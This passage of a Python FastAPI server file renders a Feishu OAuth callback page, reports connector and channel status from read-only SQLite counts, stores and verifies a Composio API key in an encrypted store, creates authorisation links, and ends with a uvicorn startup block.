_FEISHU_CALLBACK_HTML = """<!doctype html><html lang="en"><head><meta charset="utf-8">
<title>__TITLE__</title><style>
body{font:15px/1.6 -apple-system,BlinkMacSystemFont,"Segoe UI",sans-serif;
display:grid;place-items:center;min-height:100vh;margin:0;background:#f7f8f4;color:#1a1a18}
.card{background:#fff;border-radius:16px;padding:32px 40px;text-align:center;
box-shadow:0 8px 32px rgba(0,0,0,.08)}
h1{font-size:18px;margin:0 0 8px}.msg{color:#666;margin:0}
</style></head><body><div class="card"><h1>__TITLE__</h1>__BODY__</div>
<script>
const payload=__PAYLOAD__;
try{if(payload.ok){
  window.opener&&window.opener.postMessage({type:'evo.feishu.login',...payload},'*');
  localStorage.setItem('evo.feishu.identity',JSON.stringify(payload));
}}catch(e){}
setTimeout(()=>{try{window.close()}catch(e){}},1200);
</script></body></html>"""


def _feishu_callback_page(ok: bool, message: str, open_id: str = "", name: str = ""):
    """Render the OAuth callback page that hands the identity back to the opener."""
    from fastapi.responses import HTMLResponse
    import html as _html

    open_id = str(open_id or "")[:_FEISHU_ID_MAX]
    name = str(name or "")[:_FEISHU_NAME_MAX]
    if not ok:
        payload = json.dumps({"ok": False, "message": str(message)[:300]})
        title = "\u767b\u5f55\u5931\u8d25"
        body = '<p class="msg">' + _html.escape(str(message)[:300]) + "</p>"
    else:
        payload = json.dumps({"ok": True, "open_id": open_id, "name": name})
        title = "\u767b\u5f55\u6210\u529f"
        body = ('<p class="msg">\u5df2\u767b\u5f55\u4e3a <b>'
                + _html.escape(name or open_id) + "</b></p>")
    page = (_FEISHU_CALLBACK_HTML
            .replace("__TITLE__", title)
            .replace("__BODY__", body)
            # The payload is JSON-escaped already; also block a closing script tag.
            .replace("__PAYLOAD__", payload.replace("</", "<\\/")))
    return HTMLResponse(page)


@app.get("/api/connectors")
async def connectors_view(request: Request, org: str = ""):
    """连接器目录：只报真实接入状态，不伪造未接入的应用。

    Linger 的连接器页是 Composio 的应用清单（gmail/notion/slack…）。
    Zale 目前只有飞书渠道真实接通，其余应用既无 OAuth 也无 adapter，
    因此这里返回三类：
      - channels  已接通的消息渠道（读 chats/sources 真实行数）
      - knowledge 已接通的知识来源（channel_documents 行数）
      - catalog   连接器应用清单，按受信主体和组织标注状态
    """
    org_id = (org or "").strip()
    principal, denied = _work_gate(request)
    if denied is not None:
        return denied
    if principal and org_id and not principal.get("admin") and org_id not in principal.get("org_ids", []):
        return JSONResponse(status_code=403, content={"ok": False, "reason_code": "principal_org_not_authorized"})
    # 宿主的飞书历史是整机数据：工作区账号只有在组织范围内才读得到统计，
    # 没有组织的账号只拿目录，不碰宿主库。
    managed = getattr(getattr(request, "state", None), "workspace_principal", None)
    host_history = managed is None or bool(org_id)
    # 飞书渠道的真实数据在 feishu-daily-agent 的独立 SQLite 里（只读打开），
    # 不是主库 data/org.db；两侧都探一次，取有数据的那一侧。
    channels = []
    knowledge = {"documents": 0, "claims": 0, "spaces": 0}
    counts = {"chats": 0, "sources": 0, "messages": 0}
    probe_paths = [_FEISHU_DAILY_DB]
    try:
        from zale.config import resolve_config
        cfg = resolve_config()
        url = getattr(cfg, "database_url", "") or ""
        if url.startswith("sqlite:///"):
            probe_paths.append(Path(url.replace("sqlite:///", "")))
    except Exception:  # noqa: BLE001
        pass
    for db_path in (probe_paths if host_history else []):
        if not db_path.exists():
            continue
        try:
            con = sqlite3.connect(
                db_path.resolve().as_uri() + "?mode=ro", uri=True, timeout=0.25)
        except sqlite3.Error:
            continue
        try:
            con.row_factory = sqlite3.Row
            for table, key in (("chats", "chats"), ("sources", "sources"),
                               ("messages", "messages")):
                try:
                    # A host-wide history is not an organization projection.
                    columns = {r[1] for r in con.execute(f"pragma table_info({table})")}
                    if org_id and "org_id" not in columns:
                        continue
                    where = " where org_id=?" if org_id else ""
                    row = con.execute(f"select count(*) as n from {table}" + where,
                                      (org_id,) if org_id else ()).fetchone()
                    counts[key] = max(counts[key], int(row["n"] or 0))
                except sqlite3.Error:
                    pass
            try:
                row = con.execute(
                    "select count(*) as n from channel_documents where state='active'"
                    + (" and org_id=?" if org_id else ""),
                    (org_id,) if org_id else (),
                ).fetchone()
                knowledge["documents"] = max(knowledge["documents"], int(row["n"] or 0))
            except sqlite3.Error:
                pass
        finally:
            con.close()
        if counts["chats"] or counts["messages"]:
            break
    history_available = bool(counts["chats"] or counts["messages"])
    cfg = _feishu_config()
    configured = bool(cfg["app_id"] and cfg["app_secret"])
    # EH-09/EH-12: distinguish "never configured", "stored but revoked", and
    # "present but never verified against the provider". Stored history and a
    # present credential still cannot prove the grant is live, so this read never
    # claims "connected" — it only refuses to call a revoked credential usable.
    credential_state = _feishu_credential_state()
    if credential_state == "revoked":
        connection_state = "revoked"
    elif configured:
        connection_state = "configured_unverified"
    elif credential_state == "stored_unreadable":
        connection_state = "credential_unreadable"
    else:
        connection_state = "not_configured"
    channels = [{
        "id": "feishu",
        "name": "飞书",
        "kind": "channel",
        "connected": False,
        "state": connection_state,
        "historical_data": history_available,
        "available_actions": [],
        "chats": counts["chats"],
        "sources": counts["sources"],
        "messages": counts["messages"],
    }]
    knowledge["claims"] = 0
    knowledge["spaces"] = 0

    # 保留应用分组，外部账号只显示本主体的连接。
    catalog = [
        {"id": "feishu", "name": "飞书", "group": "messaging", "connected": channels[0]["connected"],
         "state": channels[0]["state"], "available_actions": [],
         "note": "群消息读取、回复审批、日报投递"},
        {"id": "gmail", "name": "Gmail", "group": "mail-calendar", "connected": False, "note": ""},
        {"id": "outlook", "name": "Outlook", "group": "mail-calendar", "connected": False, "note": ""},
        {"id": "google_calendar", "name": "Google Calendar", "group": "mail-calendar",
         "connected": False, "note": ""},
        {"id": "outlook_calendar", "name": "Outlook Calendar", "group": "mail-calendar",
         "connected": False, "note": ""},
        {"id": "calendly", "name": "Calendly", "group": "mail-calendar", "connected": False, "note": ""},
        {"id": "granola", "name": "Granola", "group": "meetings", "connected": False, "note": ""},
        {"id": "google_meet", "name": "Google Meet", "group": "meetings", "connected": False, "note": ""},
        {"id": "notion", "name": "Notion", "group": "productivity", "connected": False, "note": ""},
        {"id": "github", "name": "GitHub", "group": "productivity", "connected": False, "note": ""},
        {"id": "linear", "name": "Linear", "group": "productivity", "connected": False, "note": ""},
        {"id": "slack", "name": "Slack", "group": "messaging", "connected": False, "note": ""},
        {"id": "discord", "name": "Discord", "group": "messaging", "connected": False, "note": ""},
        {"id": "figma", "name": "Figma", "group": "design-creative", "connected": False, "note": ""},
        {"id": "canva", "name": "Canva", "group": "design-creative", "connected": False, "note": ""},
        {"id": "higgsfield", "name": "Higgsfield", "group": "multimodal", "connected": False, "note": ""},
        {"id": "fal_ai", "name": "fal.ai", "group": "multimodal", "connected": False, "note": ""},
    ]
    from zale.config import connectors_enabled
    extra = {}
    if connectors_enabled():
        if principal:
            result = await _connector_call(request, "connectors_view", {"org_id": org_id})
            if not result["ok"]:
                return result
            extra = result["data"]
        by_id = {item["id"]: item for item in extra.get("catalog", [])}
        for item in catalog:
            if item["id"] != "feishu":
                item.update(by_id.get(item["id"], {"available_actions": [], "state": "not_configured"}))
    return {
        "ok": True,
        "data": {
            "org_id": org_id,
            "channels": channels,
            "knowledge": knowledge,
            "catalog": catalog,
            "connected_count": sum(1 for item in catalog if item["connected"]),
            "composio": ({"configured": extra.get("configured", False), "enabled": True, "can_configure": bool(principal)}
                         if connectors_enabled() else _composio_state(request)),
            "connections": extra.get("connections", []),
        },
    }


# ── Composio 连接器（密钥存加密库；连接走 Composio 授权链接） ──

def _credential_subject(request: Request) -> str:
    principal = getattr(getattr(request, "state", None), "workspace_principal", None)
    if principal is None:
        principal = _hosted_principal(request)
    return str((principal or {}).get("subject") or "").strip() or "local-owner"


def _composio_state(request: Request) -> dict:
    from zale.connectors.secrets import Transport
    from zale.ports import ConnectorError
    store, error = _credential_store_or_error()
    if not error:
        transport = Transport(_credential_subject(request), store)
        try:
            hint = transport.with_api_key(lambda value: "••••" + value[-4:])
            return {"configured": True, "key_hint": hint}
        except ConnectorError:
            pass
    return {"configured": False, "key_hint": ""}


class ComposioKey(BaseModel):
    api_key: str = Field(default="", max_length=512)


class ComposioConnect(BaseModel):
    app_id: str = Field(default="", max_length=64)
    callback_url: str = Field(default="", max_length=500)


@app.post("/api/connectors/composio/key")
async def connectors_composio_key(request: Request, payload: ComposioKey):
    """保存前校验密钥，失败时保留原有版本。"""
    _, denied = _work_gate(request)
    if denied is not None:
        return denied
    api_key = (payload.api_key or "").strip()
    if len(api_key) < 10:
        return {"ok": False, "reason_code": "composio_key_too_short", "data": None}
    from zale.work.composio import ComposioError, verify_key
    try:
        await asyncio.to_thread(verify_key, api_key)
    except ComposioError as exc:
        return {"ok": False, "reason_code": exc.code, "data": None}
    store, error = _credential_store_or_error()
    if error:
        return error
    subject = _credential_subject(request)
    from zale.credentials import SecretError
    from zale.connectors.secrets import store_api_key
    try:
        store_api_key(store, subject, api_key)
    except SecretError as exc:
        return {"ok": False, "reason_code": exc.code, "data": None}
    from zale.config import connectors_enabled
    data = {"configured": True}
    if not connectors_enabled():
        data["key_hint"] = "••••" + api_key[-4:]
    return {"ok": True, "data": data}


@app.post("/api/connectors/composio/connect")
async def connectors_composio_connect(request: Request, payload: ComposioConnect):
    """为一颗应用建授权链接，返回 redirect_url 让前端弹窗打开。"""
    from zale.config import connectors_enabled
    from zale.connectors.secrets import Transport
    from zale.ids import stable_id
    from zale.ports import ConnectorError
    from zale.work.composio import ComposioError, create_link, slug_for
    if connectors_enabled():
        return await _connector_call(request, "connect_provider", {"provider": payload.app_id})
    _, denied = _work_gate(request)
    if denied is not None:
        return denied
    store, error = _credential_store_or_error()
    if error:
        return error
    subject = _credential_subject(request)
    try:
        slug = slug_for(payload.app_id)
        transport = Transport(subject, store)
        link = await asyncio.to_thread(transport.with_api_key, lambda key: create_link(
            key, slug=slug, user_id=stable_id("legacy", subject, slug)))
    except (ComposioError, ConnectorError) as exc:
        return {"ok": False, "reason_code": str(exc), "data": None}
    return {"ok": True, "data": link}


if __name__ == "__main__":
    import uvicorn
    # 部署平台通过 PORT 注入端口（默认 7860），本地默认 8800。
    # 绑定地址可通过 ZALE_HOST（优先）或 HOST 指定；容器/部署（PORT 存在或
    # Docker 的 ENV HOST=0.0.0.0）保留对外绑定，本地裸跑默认只绑 127.0.0.1。
    # （BIND_HOST 已在导入时解析；AUTO_CONFIRM 默认值随之确定，见文件上方安全开关）
    # 本地开发默认热重载：改动 agents/、server/ 下的 .py 或根目录 .env 自动重启生效；
    # 设 EVO_RELOAD=0 关闭（生产/部署容器内建议关闭）。
    host = BIND_HOST
    dev_reload = env_get("EVO_RELOAD", "1") == "1" and not env_get("PORT")
    uvicorn.run(
        "server.app:app",
        host=host,
        port=int(env_get("PORT", "8800")),
        reload=dev_reload,
        reload_dirs=str(ROOT) if dev_reload else None,
        reload_includes=["*.py", ".env"] if dev_reload else None,
    )
